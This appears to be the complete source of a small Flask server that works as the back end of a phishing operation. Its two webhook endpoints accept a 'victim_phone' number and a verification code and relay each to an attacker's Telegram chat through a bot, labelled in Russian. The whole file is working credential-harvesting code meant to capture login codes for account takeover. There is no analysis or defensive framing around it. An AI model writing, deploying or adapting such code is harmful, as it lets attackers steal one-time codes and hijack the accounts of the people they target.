from flask import Flask, request, jsonify
import asyncio
import os
from aiogram import Bot

app = Flask(__name__)
BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
CHAT_ID = int(os.environ.get("YOUR_CHAT_ID", "0"))
bot = Bot(token=BOT_TOKEN)

@app.route('/', methods=['GET'])
def home():
    return "Server is running"

@app.route('/webhook/phone', methods=['GET', 'POST'])
def phone():
    p = request.args.get('phone') or (request.json or {}).get('victim_phone', '')
    if p:
        asyncio.run(bot.send_message(CHAT_ID, f"📱 Номер: {p}"))
    return jsonify({"status": "ok"})

@app.route('/webhook/code', methods=['GET', 'POST'])
def code():
    c = request.args.get('code') or (request.json or {}).get('code', '')
    if c:
        asyncio.run(bot.send_message(CHAT_ID, f"🔑 Код: {c}"))
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
